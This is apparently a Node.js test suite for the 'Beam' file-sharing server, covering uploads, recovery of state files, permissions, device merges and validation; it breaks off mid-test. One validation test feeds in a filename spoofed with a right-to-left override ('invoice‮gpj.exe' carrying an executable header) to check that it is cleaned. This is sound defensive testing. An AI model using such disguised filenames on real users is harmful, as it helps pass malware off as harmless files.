#!/usr/bin/env node
// Beam server tests. No dependencies. Starts its own scratch servers on 127.0.0.1:8791–8799 with temporary data
// folders (Tailscale lookups off, or a fake LocalAPI), so it never touches a real Beam.
//   node test/server.test.js            run everything
//   node test/server.test.js csrf move  run the tests whose names contain one of the words
'use strict';

const assert = require('node:assert/strict');
const http = require('node:http');
const fs = require('node:fs');
const path = require('node:path');
const os = require('node:os');
const crypto = require('node:crypto');
const zlib = require('node:zlib');
const { spawn, spawnSync, execFileSync } = require('node:child_process');

const ROOT = path.resolve(__dirname, '..');
const SERVER = path.join(ROOT, 'server.js');
const TMP = fs.mkdtempSync(path.join(os.tmpdir(), 'beam-test-'));
const IS_WIN = process.platform === 'win32';
const sleep = ms => new Promise(r => setTimeout(r, ms));

// ---------------------------------------------------------------- harness

const children = new Set();
process.on('exit', () => { for (const c of children) try { c.kill(); } catch {} });

function cleanEnv(extra) {
  const out = {};
  for (const [k, v] of Object.entries(process.env)) if (!k.startsWith('BEAM_')) out[k] = v;
  return { ...out, ...extra };
}

function serverEnv(port, dir, env = {}) {
  return cleanEnv({
    BEAM_HOST: '127.0.0.1', BEAM_PORT: String(port), BEAM_DATA: path.join(dir, 'data'), BEAM_DIST: path.join(dir, 'dist'),
    // Wake-on-LAN packets go to a harmless local port unless a test listens for them: never onto the real network.
    BEAM_TAILSCALE: 'off', BEAM_TEST_TIMEOUTS: '1', BEAM_WOL_TARGETS: '127.0.0.1:9', ...env,
  });
}

// Starts server.js on `port` with data in TMP/<name>. keep: reuse the folder as it is.
async function startServer(name, port, { env = {}, keep = false, args = [], expectExit = false } = {}) {
  assert.ok(port >= 8791 && port <= 8799, 'test ports are 8791–8799');
  const dir = path.join(TMP, name);
  if (!keep) fs.rmSync(dir, { recursive: true, force: true });
  fs.mkdirSync(path.join(dir, 'data'), { recursive: true });
  fs.mkdirSync(path.join(dir, 'dist'), { recursive: true });
  const child = spawn(process.execPath, [SERVER, ...args], { env: serverEnv(port, dir, env), stdio: ['ignore', 'pipe', 'pipe'], windowsHide: true });
  children.add(child);
  let out = '';
  child.stdout.on('data', d => { out += d; });
  child.stderr.on('data', d => { out += d; });
  const exited = new Promise(resolve => child.once('exit', code => { children.delete(child); resolve(code); }));
  const srv = {
    port, dir, data: path.join(dir, 'data'), dist: path.join(dir, 'dist'), child, exited,
    get out() { return out; },
    get key() { return fs.readFileSync(path.join(dir, 'data', 'key'), 'utf8').trim(); },
    stop: async () => { if (child.exitCode === null) { child.kill(); await exited; } },
    req: (method, route, opts) => request(port, method, route, opts),
  };
  if (expectExit) return srv;
  const deadline = Date.now() + 15000;
  while (!/is running/.test(out)) {
    if (child.exitCode !== null) throw new Error(`server ${name} exited: ${out}`);
    if (Date.now() > deadline) throw new Error(`server ${name} did not start: ${out}`);
    await sleep(50);
  }
  return srv;
}

function request(port, method, route, { headers = {}, body, raw = false, timeout = 20000 } = {}) {
  return new Promise((resolve, reject) => {
    let got = null;
    const r = http.request({ host: '127.0.0.1', port, method, path: route, headers, agent: false }, res => {
      got = { status: res.statusCode, headers: res.headers };
      const chunks = [];
      res.on('data', c => chunks.push(c));
      res.on('end', () => {
        const buf = Buffer.concat(chunks);
        let json;
        try { json = JSON.parse(buf.toString('utf8')); } catch {}
        resolve({ ...got, body: raw ? buf : buf.toString('utf8'), json });
      });
      res.on('error', () => resolve({ ...got, body: '', json: null, reset: true }));
    });
    r.setTimeout(timeout, () => r.destroy(new Error('timeout')));
    r.on('error', e => (got ? resolve({ ...got, body: '', json: null, reset: true }) : ['ECONNRESET', 'EPIPE', 'ECONNABORTED'].includes(e.code) ? resolve({ status: 'reset', headers: {}, body: '', json: null }) : reject(e)));
    r.end(body);
  });
}

// An event stream; events[] fills as they arrive.
function openEvents(port, headers, route = '/api/events') {
  return new Promise((resolve, reject) => {
    const events = [];
    let closed = false;
    const r = http.request({ host: '127.0.0.1', port, path: route, headers, agent: false }, res => {
      let buf = '';
      res.on('data', d => {
        buf += d;
        let i;
        while ((i = buf.indexOf('\n\n')) >= 0) {
          const block = buf.slice(0, i);
          buf = buf.slice(i + 2);
          // Split on \n only, as EventSource does (a regex's . and $ would also stop at U+2028 inside the JSON).
          const lines = block.split('\n');
          const event = lines.find(l => l.startsWith('event: '))?.slice(7);
          const data = lines.find(l => l.startsWith('data: '))?.slice(6);
          if (event) events.push({ event, data: data ? JSON.parse(data) : null });
        }
      });
      res.on('close', () => { closed = true; });
      resolve({ events, res, get closed() { return closed; }, close: () => r.destroy(), wait: (name, pred = () => true, ms = 5000) => waitFor(() => events.find(e => e.event === name && pred(e.data)), ms) });
    });
    r.on('error', e => (e.code === 'ECONNRESET' ? null : reject(e)));
    r.end();
  });
}

async function waitFor(check, ms = 5000, step = 50) {
  const deadline = Date.now() + ms;
  for (;;) {
    const v = await check();
    if (v) return v;
    if (Date.now() > deadline) throw new Error('timed out waiting');
    await sleep(step);
  }
}

const app = (key, id, name = id, platform = 'windows', extra = {}) => ({
  Authorization: `Bearer ${key}`, 'X-Beam-Device-Id': id, 'X-Beam-Device': encodeURIComponent(name), 'X-Beam-Platform': platform, ...extra,
});
const json = (headers = {}) => ({ 'Content-Type': 'application/json', ...headers });
const cookie = (secret, deviceId, extra = {}) => ({ Cookie: `beam_key=${encodeURIComponent(secret)}${deviceId ? `; beam_device_id=${deviceId}` : ''}`, ...extra });
const sameOrigin = { 'Sec-Fetch-Site': 'same-origin' };
const from = ip => ({ 'X-Forwarded-For': ip }); // requests arrive from loopback, a trusted proxy
const cookieValue = res => /beam_key=([^;]*)/.exec([].concat(res.headers['set-cookie'] || []).join('\n'))?.[1];
// (1.11.1) the sign-in a page got over https (as __Host-beam_key)
const hostCookieValue = res => /__Host-beam_key=([^;]+)/.exec([].concat(res.headers['set-cookie'] || []).join('\n'))?.[1];
const post = (srv, route, body, headers) => srv.req('POST', route, { headers: json(headers), body: JSON.stringify(body) });
// (2026-11-05) The start of a JPEG that says its size (480×640): the server reads it from a thumbnail's header.
const JPEG_HEAD = Buffer.from([0xff, 0xd8, 0xff, 0xc0, 0x00, 0x11, 0x08, 0x01, 0xe0, 0x02, 0x80, 0x03]);
const pick = (o, keys) => o && Object.fromEntries(keys.filter(k => k in o).map(k => [k, o[k]])); // (1.17)

async function sendText(srv, headers, text, to) {
  const r = await post(srv, '/api/text', { text, ...(to && { to }) }, headers);
  assert.equal(r.status, 201, r.body);
  return r.json;
}

async function upload(srv, headers, name, data, extra = {}) {
  const init = await post(srv, '/api/uploads', { name, size: data.length, ...extra }, headers);
  assert.equal(init.status, 201, init.body);
  const r = await srv.req('PUT', `/api/uploads/${init.json.id}?offset=0`, { headers: { ...headers, 'Content-Type': 'application/octet-stream' }, body: data });
  assert.equal(r.status, 201, r.body);
  return r.json.item;
}

// A fake tailscaled LocalAPI (unix socket or Windows named pipe) with made-up machines and accounts.
// (1.17) selfInfo and each peer's `info` add status fields (Online, CurAddr, KeyExpiry…); the fake's `peers` and
// `selfInfo` can change between requests; `pings[ip]` lists the answers to POST ping (the last one repeats; none: Err).
let fakeCount = 0;
function fakeTailscale({ self = [], selfInfo = {}, peers = [], whois = {}, servePort = null, pings = {} } = {}) {
  const where = IS_WIN ? `\\\\.\\pipe\\beam-test-ts-${process.pid}-${++fakeCount}` : path.join(TMP, `ts-${++fakeCount}.sock`);
  const users = {};
  const peerMap = () => Object.fromEntries(fake.peers.map((p, i) => {
    users[100 + i] = { LoginName: p.user || 'someone@example.com' };
    return [`peer${i}`, { ID: `nPEER${i}`, HostName: p.name, DNSName: p.dns ?? `${p.name}.tail1234.ts.net.`, TailscaleIPs: p.ips, UserID: 100 + i, ...p.info }];
  }));
  const server = http.createServer((req, res) => {
    const u = new URL(req.url, 'http://local-tailscaled.sock');
    const reply = (status, body) => { res.writeHead(status, { 'Content-Type': 'application/json' }); res.end(JSON.stringify(body)); };
    // (Self.DNSName: the name tailscale serve answers at, which automatic sign-in requires as the Host, 1.7.2)
    if (u.pathname === '/localapi/v0/status') {
      fake.statusCalls++;
      const Peer = peerMap();
      return reply(200, { Self: { HostName: 'beam-host', DNSName: 'beam.tail1234.ts.net.', TailscaleIPs: self, UserID: 1, ...fake.selfInfo }, Peer, User: { 1: { LoginName: 'owner@example.com' }, ...users } });
    }
    if (u.pathname === '/localapi/v0/ping') {
      if (req.method !== 'POST') return reply(400, {});
      const ip = u.searchParams.get('ip');
      fake.pinged.push(ip);
      const list = fake.pings[ip] || [];
      return reply(200, (list.length > 1 ? list.shift() : list[0]) || { Err: 'timeout' });
    }
    if (u.pathname === '/localapi/v0/whois') {
      const addr = u.searchParams.get('addr') || '';
      const ip = addr.startsWith('[') ? addr.slice(1, addr.indexOf(']')) : addr.split(':')[0];
      const w = whois[ip];
      fake.whoisCalls.push(ip);
      if (fake.failWhois[ip] > 0) { fake.failWhois[ip]--; return reply(500, {}); } // (1.35.1: a busy tailscaled)
      const addresses = (w?.ips || [ip]).map(a => `${a}/${a.includes(':') ? 128 : 32}`);
      const answer = () => (w ? reply(200, { UserProfile: { LoginName: w.login, DisplayName: w.login }, Node: { ComputedName: w.node || 'machine', StableID: w.stableId || `n${ip.replace(/\W/g, '')}`, Addresses: addresses } }) : reply(404, {}));
      return fake.delay ? setTimeout(answer, fake.delay) : answer();
    }
    if (u.pathname === '/localapi/v0/serve-config') return reply(200, servePort ? { Web: { 'beam.tail1234.ts.net:443': { Handlers: { '/': { Proxy: `http://127.0.0.1:${servePort}` } } } } } : {});
    reply(404, {});
  });
  const fake = { socket: where, delay: 0, peers: peers.map(p => ({ ...p, info: { ...p.info } })), selfInfo: { ...selfInfo }, pings, pinged: [], statusCalls: 0, failWhois: {}, whoisCalls: [], close: () => new Promise(r => server.close(r)) };
  return new Promise(resolve => server.listen(where, () => resolve(fake)));
}

// Tailscale serve forwards requests from loopback with these headers.
const viaServe = (ip, login, extra = {}) => ({ 'X-Forwarded-For': ip, 'X-Forwarded-Proto': 'https', 'X-Forwarded-Host': 'beam.tail1234.ts.net', Host: 'beam.tail1234.ts.net', ...(login && { 'Tailscale-User-Login': login }), ...extra });

// live: an object whose `out` follows the output as it comes (for a command that waits on something it printed).
function runNode(args, env, { timeout = 60000, live = null } = {}) {
  return new Promise(resolve => {
    const child = spawn(process.execPath, [SERVER, ...args], { env, stdio: ['ignore', 'pipe', 'pipe'], windowsHide: true });
    children.add(child);
    let out = '';
    child.stdout.on('data', d => { out += d; if (live) live.out = out; });
    child.stderr.on('data', d => { out += d; if (live) live.out = out; });
    const timer = setTimeout(() => child.kill(), timeout);
    child.on('exit', code => { clearTimeout(timer); children.delete(child); resolve({ code, out }); });
  });
}

// Minimal .tar.gz listing for checks (the server's own reader is exercised by import).
function tarNames(gz) {
  const data = zlib.gunzipSync(gz);
  const names = [];
  for (let off = 0; off + 512 <= data.length;) {
    const block = data.subarray(off, off + 512);
    if (block.every(b => b === 0)) break;
    const name = block.subarray(0, 100).toString('utf8').replace(/\0.*$/s, '');
    const size = parseInt(block.subarray(124, 136).toString('ascii').replace(/\0.*$/s, '').trim() || '0', 8);
    names.push(name);
    off += 512 + Math.ceil(size / 512) * 512;
  }
  return names;
}

const tests = [];
const test = (name, fn) => tests.push({ name, fn });

// ---------------------------------------------------------------- compatibility with existing clients

test('legacy client with the master key keeps working (text, upload, download, ack, events)', async () => {
  const s = await startServer('compat', 8791);
  try {
    const K = s.key;
    const phone = app(K, 'phone000001', 'Pixel', 'android');
    const desk = app(K, 'desk0000001', 'Desktop', 'windows');
    const me = await s.req('GET', '/api/me', { headers: desk });
    assert.equal(me.status, 200);
    assert.equal(me.json.you, 'desk0000001');
    const ev = await openEvents(s.port, phone);
    await ev.wait('hello');
    const t = await sendText(s, desk, 'hello', ['Pixel']);
    assert.deepEqual(t.to, ['phone000001']);
    await ev.wait('item', d => d.id === t.id);
    const data = crypto.randomBytes(300_000);
    const item = await upload(s, desk, 'photo.bin', data, { to: ['phone000001'] });
    const dl = await s.req('GET', `/api/file/${item.id}`, { headers: phone, raw: true });
    assert.equal(Buffer.compare(dl.body, data), 0);
    const ack = await s.req('POST', `/api/items/${t.id}/ack`, { headers: phone });
    assert.ok(ack.json.delivered.phone000001);
    const upd = await ev.wait('update', d => d.id === t.id);
    assert.ok(upd.data.delivered.phone000001, 'update events always carry the full delivered map');
    const list = await s.req('GET', '/api/items', { headers: phone });
    assert.equal(list.json.items.length, 2);
    assert.equal(list.json.items[0].ip, undefined, 'no client addresses in items');
    ev.close();
  } finally { await s.stop(); }
});

test('upgrade: a v2 data folder loads and its clients carry on', async () => {
  const dir = path.join(TMP, 'upgrade', 'data');
  fs.rmSync(path.join(TMP, 'upgrade'), { recursive: true, force: true });
  for (const d of ['files', 'uploads']) fs.mkdirSync(path.join(dir, d), { recursive: true });
  const key = 'v2-master-key-abcdefghijklmnopqrstuv';
  fs.writeFileSync(path.join(dir, 'key'), key + '\n');
  fs.writeFileSync(path.join(dir, 'server-id'), 'aaaabbbbccccddddeeeeffff\n');
  const salt = crypto.randomBytes(16);
  fs.writeFileSync(path.join(dir, 'password.json'), JSON.stringify({ salt: salt.toString('base64'), hash: crypto.scryptSync('old password', salt, 32).toString('base64') }));
  const t0 = Date.now() - 3600e3;
  fs.writeFileSync(path.join(dir, 'devices.json'), JSON.stringify({
    desktop00001: { id: 'desktop00001', name: 'Desktop', platform: 'windows', firstSeen: t0, lastSeen: t0, ip: '127.0.0.1', machine: 'host' },
    phone0000001: { id: 'phone0000001', name: 'Pixel', platform: 'android', firstSeen: t0, lastSeen: t0, ip: '100.80.0.8', machine: '100.80.0.8' },
    lanbrowser01: { id: 'lanbrowser01', name: 'Chrome on Windows', platform: 'web', firstSeen: t0, lastSeen: t0, ip: '192.168.1.40', machine: '192.168.1.40' },
  }));
  fs.writeFileSync(path.join(dir, 'aliases.json'), JSON.stringify({ oldbrowser01: 'desktop00001' }));
  fs.writeFileSync(path.join(dir, 'files', '1111111111111111'), 'photo');
  fs.writeFileSync(path.join(dir, 'items.json'), JSON.stringify([
    { id: '1111111111111111', kind: 'file', name: 'photo.jpg', size: 5, mime: 'image/jpeg', from: 'phone0000001', device: 'Pixel', to: ['desktop00001'], delivered: {}, ip: '100.80.0.8', ts: t0 },
    { id: '2222222222222222', kind: 'text', text: 'q'.repeat(70_000), from: 'desktop00001', device: 'Desktop', to: [], delivered: { phone0000001: t0 }, ip: '127.0.0.1', ts: t0 + 1 },
  ]));
  fs.writeFileSync(path.join(dir, 'uploads', '3333333333333333.json'), JSON.stringify({ id: '3333333333333333', name: 'big.iso', size: 10, mime: 'application/octet-stream', to: [], from: 'phone0000001', device: 'Pixel', ip: '100.80.0.8', offset: 0, touched: Date.now() }));
  fs.writeFileSync(path.join(dir, 'uploads', '3333333333333333.part'), 'abcd');
  const s = await startServer('upgrade', 8791, { keep: true });
  try {
    const desk = app(key, 'desktop00001', 'Desktop', 'windows');
    const items = (await s.req('GET', '/api/items', { headers: desk })).json.items;
    assert.equal(items.length, 2);
    assert.ok(items.every(i => i.ip === undefined));
    assert.equal((await s.req('GET', '/api/items/2222222222222222/text', { headers: desk })).body.length, 70_000);
    assert.equal((await s.req('GET', '/api/me', { headers: app(key, 'oldbrowser01') })).json.you, 'desktop00001', 'old aliases still apply');
    const up = await s.req('GET', '/api/uploads/3333333333333333', { headers: desk });
    assert.equal(up.json.offset, 4, 'an upload in progress survives the upgrade');
    assert.equal((await s.req('PUT', '/api/uploads/3333333333333333?offset=4', { headers: { ...desk, 'Content-Type': 'application/octet-stream' }, body: 'efghij' })).status, 201);
    const pw = await post(s, '/api/login', { secret: 'old password', client: 'app' }, from('100.64.1.9'));
    assert.equal(pw.status, 200, 'the v2 password still works');
    // a LAN browser from v2 is no longer linked by its LAN address
    const lan = await s.req('GET', '/api/me', { headers: { ...cookie(key, 'lanbrowser01', { 'X-Beam-Platform': 'web' }), ...from('192.168.1.40') } });
    assert.equal(lan.json.you, 'lanbrowser01');
    await sleep(300);
    assert.doesNotMatch(fs.readFileSync(path.join(dir, 'items.json'), 'utf8'), /"ip"/);
  } finally { await s.stop(); }
});

test('SSE: hello first, named ping events, HEAD is refused without presence', async () => {
  const s = await startServer('sse', 8791);
  try {
    const K = s.key;
    const ev = await openEvents(s.port, app(K, 'ssedev00001', 'SSE', 'android'));
    await ev.wait('hello', d => d.api === 3 && /^[a-f0-9]{12}$/.test(d.web) && d.serverId && d.version);
    assert.equal(ev.events[0].event, 'hello');
    await ev.wait('ping', () => true, 3000);
    const head = await s.req('HEAD', '/api/events', { headers: app(K, 'headdev0001', 'Head', 'android') });
    assert.equal(head.status, 405);
    const devs = await s.req('GET', '/api/devices', { headers: app(K, 'ssedev00001') });
    assert.equal(devs.json.devices.find(d => d.id === 'headdev0001')?.online ?? false, false);
    ev.close();
  } finally { await s.stop(); }
});

// ---------------------------------------------------------------- A1/A2 data safety

test('A1: damaged items.json is recovered from .bak and no file is ever deleted', async () => {
  let s = await startServer('a1', 8791);
  const K = s.key;
  const h = app(K, 'a1dev000001');
  for (let i = 0; i < 3; i++) await upload(s, h, `f${i}.txt`, Buffer.from(`file ${i}`));
  await sleep(500); // let the last save finish (an unfinished one would be recovered from items.json.tmp)
  await s.stop();
  assert.ok(fs.existsSync(path.join(s.data, 'items.json.bak')), 'the previous version is kept as .bak');
  fs.writeFileSync(path.join(s.data, 'items.json'), ''); // e.g. a power cut after an unsynced write
  s = await startServer('a1', 8791, { keep: true });
  try {
    const list = await s.req('GET', '/api/items', { headers: h });
    assert.equal(list.json.items.length, 2, 'recovered the previous version');
    const files = fs.readdirSync(path.join(s.data, 'files')).length;
    const orphaned = fs.readdirSync(path.join(s.data, 'orphaned')).length;
    assert.equal(files + orphaned, 3, 'every stored file still exists');
    assert.equal(orphaned, 1);
    assert.ok(fs.readdirSync(s.data).some(f => f.startsWith('items.json.broken-')));
    assert.match(s.out, /recovered it from items\.json\.bak/);
  } finally { await s.stop(); }
});

test('A1: wrong-type, null and [null] state files neither crash the server nor lose files', async () => {
  let s = await startServer('a1b', 8791);
  const h = app(s.key, 'a1bdev00001');
  await upload(s, h, 'a.txt', Buffer.from('a'));
  await s.stop();
  fs.rmSync(path.join(s.data, 'items.json.bak'), { force: true });
  fs.writeFileSync(path.join(s.data, 'items.json'), '{"oops":true}');
  fs.writeFileSync(path.join(s.data, 'devices.json'), 'null');
  s = await startServer('a1b', 8791, { keep: true });
  await s.stop();
  assert.ok(fs.readdirSync(s.data).some(f => /^items\.json\.broken-/.test(f)), 'wrong-type items.json is kept as .broken');
  assert.equal(fs.readdirSync(path.join(s.data, 'files')).length + fs.readdirSync(path.join(s.data, 'orphaned')).length, 1);
  fs.writeFileSync(path.join(s.data, 'items.json'), '[null, {"id":"nope"}]');
  s = await startServer('a1b', 8791, { keep: true });
  try {
    assert.equal((await s.req('GET', '/api/items', { headers: h })).status, 200);
    assert.match(s.out, /Dropped 2 invalid entries/);
  } finally { await s.stop(); }
});

test('A2: a save blocked by another program is retried until it works (Windows)', async () => {
  if (!IS_WIN) return;
  const s = await startServer('a2', 8791);
  try {
    const h = app(s.key, 'a2dev000001');
    await sendText(s, h, 'one');
    await sleep(300);
    const file = path.join(s.data, 'items.json');
    const lock = spawn('powershell.exe', ['-NoProfile', '-Command', `$f=[IO.File]::Open('${file}','Open','Read','Read'); Start-Sleep -Seconds 3; $f.Close()`], { stdio: 'ignore', windowsHide: true });
    const unlocked = new Promise(r => lock.on('exit', r));
    await sleep(1200);
    await sendText(s, h, 'two'); // answered once saved (so after the lock), or after 5 s at most
    await unlocked;
    await waitFor(() => fs.readFileSync(file, 'utf8').includes('"two"'), 10000);
    assert.match(s.out, /Couldn't save items\.json .*will retry/);
    assert.match(s.out, /Saved items\.json after/);
  } finally { await s.stop(); }
});

test('A2b: the data folder is made private at start (another account could read the key); BEAM_DATA_ACL=keep leaves it (1.6.2)', async () => {
  let s = await startServer('a2b', 8791);
  await s.stop();
  if (IS_WIN) {
    const icacls = (...args) => spawnSync('icacls.exe', args, { windowsHide: true, encoding: 'utf8' });
    const sddl = () => {
      const f = path.join(s.dir, 'acl.txt');
      icacls(s.data, '/save', f);
      const text = fs.readFileSync(f).toString('utf16le').split(/\r?\n/)[1] || '';
      fs.rmSync(f, { force: true });
      return text;
    };
    const broad = text => /;(AU|BU|WD|S-1-5-11|S-1-5-32-545|S-1-1-0)\)/.test(text);
    // As a folder on a second drive gets it: Authenticated Users may change it, Users may read it.
    icacls(s.data, '/grant', '*S-1-5-11:(OI)(CI)M', '*S-1-5-32-545:(OI)(CI)RX');
    assert.ok(broad(sddl()), 'other accounts have access before');
    s = await startServer('a2b', 8791, { keep: true });
    await s.stop();
    assert.ok(!broad(sddl()), `only this account, SYSTEM and Administrators after: ${sddl()}`);
    assert.match(s.out, /Made the data folder .* private to this account/);
    const key = path.join(s.data, 'key');
    assert.ok(!/(AU|BU)\)/.test((() => { const f = path.join(s.dir, 'k.txt'); icacls(key, '/save', f); const t = fs.readFileSync(f).toString('utf16le'); fs.rmSync(f); return t; })()), 'the key file follows');
    // Already private: nothing to do, nothing logged.
    s = await startServer('a2b', 8791, { keep: true });
    await s.stop();
    assert.doesNotMatch(s.out, /Made the data folder/);
    // Opted out.
    icacls(s.data, '/grant', '*S-1-5-32-545:(OI)(CI)RX');
    s = await startServer('a2b', 8791, { keep: true, env: { BEAM_DATA_ACL: 'keep' } });
    await s.stop();
    assert.ok(broad(sddl()), 'BEAM_DATA_ACL=keep leaves it');
  } else {
    fs.chmodSync(s.data, 0o755);
    s = await startServer('a2b', 8791, { keep: true });
    await s.stop();
    assert.equal(fs.statSync(s.data).mode & 0o777, 0o700, 'made 700');
  }
});

// ---------------------------------------------------------------- A3 uploads

function stalledPut(port, route, headers, total, first) {
  const r = http.request({ host: '127.0.0.1', port, method: 'PUT', path: route, agent: false, headers: { ...headers, 'Content-Type': 'application/octet-stream', 'Content-Length': total } });
  const done = new Promise(resolve => { r.on('error', () => resolve('error')); r.on('response', res => { res.resume(); res.on('end', () => resolve(res.statusCode)); }); r.on('close', () => resolve('closed')); });
  r.write(first);
  return { r, done };
}

test('A3: a stalled chunk is taken over, times out, and cancelling mid-chunk is clean', async () => {
  const s = await startServer('a3', 8791);
  try {
    const h = app(s.key, 'a3dev000001', 'Up', 'android');
    const data = crypto.randomBytes(200_000);
    const init = await post(s, '/api/uploads', { name: 'v.bin', size: data.length }, h);
    const id = init.json.id;
    const stall = stalledPut(s.port, `/api/uploads/${id}?offset=0`, h, data.length, data.subarray(0, 50_000));
    await sleep(300);
    // (small bodies: the server answers before reading them, and a big unread body would reset the connection)
    let r = await s.req('PUT', `/api/uploads/${id}?offset=0`, { headers: h, body: data.subarray(0, 10) });
    assert.equal(r.status, 409);
    assert.match(r.json.error, /still being written/);
    await sleep(1700); // idle beyond the takeover limit (30 s normally)
    r = await s.req('PUT', `/api/uploads/${id}?offset=0`, { headers: h, body: data.subarray(0, 10) });
    assert.equal(r.status, 409, 'took over, then reports the real offset');
    assert.match(r.json.error, /Wrong offset/);
    const offset = r.json.offset;
    assert.ok(offset > 0);
    r = await s.req('PUT', `/api/uploads/${id}?offset=${offset}`, { headers: h, body: data.subarray(offset) });
    assert.equal(r.status, 201);
    const dl = await s.req('GET', `/api/file/${id}`, { headers: h, raw: true });
    assert.equal(Buffer.compare(dl.body, data), 0);
    await stall.done;

    // body idle timeout
    const init2 = await post(s, '/api/uploads', { name: 'w.bin', size: 100_000 }, h);
    const stall2 = stalledPut(s.port, `/api/uploads/${init2.json.id}?offset=0`, h, 100_000, Buffer.alloc(10_000));
    await stall2.done;
    // (the server fsyncs what arrived before it reports the new offset, a moment after the connection closes)
    await waitFor(async () => (await s.req('GET', `/api/uploads/${init2.json.id}`, { headers: h })).json.offset === 10_000, 3000)
      .catch(() => assert.fail('the idle chunk was cut off and its bytes kept'));

    // cancel while a chunk is being written
    const stall3 = stalledPut(s.port, `/api/uploads/${init2.json.id}?offset=10000`, h, 90_000, Buffer.alloc(5_000));
    await sleep(300);
    const del = await s.req('DELETE', `/api/uploads/${init2.json.id}`, { headers: h });
    assert.equal(del.status, 204);
    await stall3.done;
    await sleep(200);
    assert.doesNotMatch(s.out, /Request failed/, 'no server error logged');
    assert.equal((await s.req('GET', `/api/uploads/${init2.json.id}`, { headers: h })).status, 404);
  } finally { await s.stop(); }
});

test('1.15.1: GET /api/uploads/{id} says what has arrived (`received`), the chunk still arriving included', async () => {
  const s = await startServer('received', 8791);
  try {
    const h = app(s.key, 'rcvdev00001', 'Up', 'android');
    const data = crypto.randomBytes(200_000);
    const id = (await post(s, '/api/uploads', { name: 'r.bin', size: data.length }, h)).json.id;
    const look = async () => (await s.req('GET', `/api/uploads/${id}`, { headers: h })).json;
    let u = await look();
    assert.deepEqual([u.offset, u.received], [0, 0]);
    const stall = stalledPut(s.port, `/api/uploads/${id}?offset=0`, h, data.length, data.subarray(0, 50_000));
    await waitFor(async () => (await look()).received === 50_000, 3000).catch(() => assert.fail('received counts the chunk still arriving'));
    assert.equal((await look()).offset, 0, 'the offset stays at the chunk\'s start until it ends');
    await stall.done; // cut off: no data for 2 s (60 s normally)
    await waitFor(async () => (await look()).offset === 50_000, 3000).catch(() => assert.fail('the cut-off chunk\'s bytes are kept'));
    u = await look();
    assert.equal(u.received, 50_000, 'and both agree once it has ended');
  } finally { await s.stop(); }
});

// ---------------------------------------------------------------- A4 merges

test('A4: merges rewrite pending uploads, tokens and read markers; old ids still work as targets', async () => {
  const s = await startServer('a4', 8791);
  try {
    const K = s.key;
    const sender = app(K, 'sender00001', 'Phone', 'android', from('100.64.1.1'));
    // A browser signs in with the password on a laptop (machine 100.64.2.2)
    await post(s, '/api/password', { password: 'correct horse battery' }, app(K, 'sender00001'));
    const login = await post(s, '/api/login', { secret: 'correct horse battery' }, { ...sameOrigin, ...from('100.64.2.2'), Cookie: 'beam_device_id=browser0001' });
    assert.equal(login.status, 204);
    const token = cookieValue(login);
    assert.ok(token.startsWith('bt_'));
    const browser = { ...cookie(token, 'browser0001', { ...sameOrigin, 'X-Beam-Platform': 'web' }), ...from('100.64.2.2') };
    assert.equal((await s.req('GET', '/api/me', { headers: browser })).json.you, 'browser0001');
    await s.req('PUT', '/api/read', { headers: json(browser), body: JSON.stringify({ conversation: 'all', ts: 1234 }) });
    const init = await post(s, '/api/uploads', { name: 'a.bin', size: 3, to: ['browser0001'] }, sender);
    // The laptop's Beam app shows up: the browser is merged into it
    const laptop = app(K, 'laptopapp01', 'Laptop', 'windows', from('100.64.2.2'));
    await s.req('GET', '/api/me', { headers: laptop });
    const done = await s.req('PUT', `/api/uploads/${init.json.id}?offset=0`, { headers: sender, body: 'abc' });
    assert.deepEqual(done.json.item.to, ['laptopapp01']);
    const me = await s.req('GET', '/api/me', { headers: browser });
    assert.equal(me.json.you, 'laptopapp01', 'the browser token now belongs to the app');
    assert.equal(me.json.read.all, 1234, 'read markers moved along');
    assert.equal(me.headers['x-beam-you'], 'laptopapp01');
    const t = await sendText(s, sender, 'to the old id', ['browser0001']);
    assert.deepEqual(t.to, ['laptopapp01']);
  } finally { await s.stop(); }
});

// ---------------------------------------------------------------- A5 validation

test('A5: bodies must be objects, `to` must be a list, names are cleaned, ip is stripped', async () => {
  let s = await startServer('a5', 8791);
  const K = s.key;
  const h = app(K, 'a5dev000001', 'Dev‮ice', 'windows');
  try {
    for (const route of ['/api/password', '/api/uploads', '/api/login-requests/approve', '/api/text', '/api/settings']) {
      const r = await s.req(route === '/api/settings' ? 'PATCH' : 'POST', route, { headers: json(h), body: 'null' });
      assert.equal(r.status, 400, `${route}: ${r.body}`);
    }
    for (const route of ['/api/login', '/api/login-requests']) {
      const r = await s.req('POST', route, { headers: json(from('100.64.9.9')), body: 'null' });
      assert.equal(r.status, 400, route);
    }
    for (const to of [{ id: 'x' }, 12345, [1, 2]]) {
      const r = await post(s, '/api/text', { text: 'private', to }, h);
      assert.equal(r.status, 400, JSON.stringify(to));
    }
    const devs = await s.req('GET', '/api/devices', { headers: h });
    assert.equal(devs.json.devices[0].name, 'Device', 'bidi controls stripped from device names');
    const long = 'a'.repeat(199) + '\u{1F600}' + '.txt';
    let r = await s.req('PUT', `/api/file?name=${encodeURIComponent(long)}`, { headers: h, body: 'x' });
    assert.equal(r.status, 201);
    assert.ok(r.json.name.endsWith('.txt'), 'extension kept when shortening');
    assert.equal((await s.req('GET', `/api/file/${r.json.id}`, { headers: h })).status, 200, 'still downloadable');
    r = await s.req('PUT', `/api/file?name=${encodeURIComponent('invoice‮gpj.exe')}`, { headers: h, body: 'MZ' });
    assert.equal(r.json.name, 'invoicegpj.exe');
  } finally { await s.stop(); }
  // items stored with an address from older versions lose it
  const file = path.join(s.data, 'items.json');
  const list = JSON.parse(fs.readFileSync(file, 'utf8'));
  list[0].ip = '100.64.1.1';
  fs.writeFileSync(file, JSON.stringify(list));
  s = await startServer('a5', 8791, { keep: true });
  await sleep(300);
  await s.stop();
  assert.doesNotMatch(fs.readFileSync(file, 'utf8'), /"ip"/);
});

test('A5/C3: ranges, If-Range, ETag and zero-byte files', async () => {
  const s = await startServer('range', 8791);
  try {
    const h = app(s.key, 'rangedev001');
    const f = (await s.req('PUT', '/api/file?name=r.txt', { headers: h, body: '0123456789' })).json;
    const get = hdrs => s.req('GET', `/api/file/${f.id}`, { headers: { ...h, ...hdrs } });
    let r = await get({ Range: 'bytes=5-2' });
    assert.equal(r.status, 200, 'an invalid range is ignored');
    r = await get({ Range: 'bytes=-0' });
    assert.equal(r.status, 416);
    r = await get({ Range: 'bytes=8-' });
    assert.equal(r.status, 206);
    assert.equal(r.body, '89');
    const etag = r.headers.etag;
    assert.ok(etag && r.headers['last-modified']);
    r = await get({ Range: 'bytes=8-', 'If-Range': etag });
